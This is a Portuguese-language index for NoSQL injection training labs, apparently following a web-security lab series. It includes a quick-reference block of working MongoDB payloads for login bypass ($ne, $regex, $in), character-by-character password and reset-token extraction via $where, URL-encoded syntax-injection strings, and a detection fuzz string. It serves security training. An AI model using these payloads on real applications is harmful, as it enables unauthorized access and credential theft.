# NoSQL Injection — Índice de Labs

NoSQL Injection permite interferir em queries de bancos NoSQL (MongoDB, CouchDB, Redis) manipulando a entrada sem usar SQL. Os ataques exploram operadores do banco (`$ne`, `$where`, `$regex`) ou quebram a sintaxe da query.

| # | Arquivo | Nome | Nível | Tipo |
|---|---------|------|-------|------|
| 01 | [lab-01-detecting-nosql-injection.md](lab-01-detecting-nosql-injection.md) | Detecting NoSQL Injection | Practitioner | Syntax injection / filtro de categoria |
| 02 | [lab-02-operator-injection-auth-bypass.md](lab-02-operator-injection-auth-bypass.md) | Operator Injection to Bypass Authentication | Practitioner | `$ne` / `$regex` / `$in` no login |
| 03 | [lab-03-operator-injection-extract-data.md](lab-03-operator-injection-extract-data.md) | Operator Injection to Extract Data | Practitioner | Extração char-por-char via booleano |
| 04 | [lab-04-extract-unknown-fields-where.md](lab-04-extract-unknown-fields-where.md) | Operator Injection to Extract Unknown Fields | Practitioner | `$where` / `Object.keys(this)` |

## Payloads de Referência Rápida

```javascript
// Operator injection no JSON — bypass de autenticação
{"username": {"$ne": ""}, "password": {"$ne": ""}}
{"username": {"$regex": "admin.*"}, "password": {"$ne": ""}}
{"username": {"$in": ["admin","administrator","root"]}, "password": {"$ne": ""}}

// Extração via $where — char por char
{"$where": "this.password[0]=='a'"}
{"$where": "Object.keys(this)[3].match('^.{0}p.*')"}
{"$where": "this.resetToken.match('^.{0}a.*')"}

// URL-encoded — syntax injection
/filter?category=Gifts'||'1'=='1
/users/administrator' && this.password.length < 30 || 'a'=='b
/users/administrator' && this.password[0]=='a' || 'a'=='b
```

## Operadores MongoDB para Injeção

| Operador | Função | Uso em ataque |
|---|---|---|
| `$ne` | Not Equal | Bypass de autenticação |
| `$gt` / `$lt` | Greater/Less than | Comparações bypass |
| `$regex` | Regex matching | Extração char-por-char |
| `$where` | Expressão JavaScript | Execução de código arbitrário |
| `$in` | Valores em array | Testar múltiplos valores |

## Fuzz String de Detecção

```
'"`{ ;$Foo} $Foo \xYZ
```
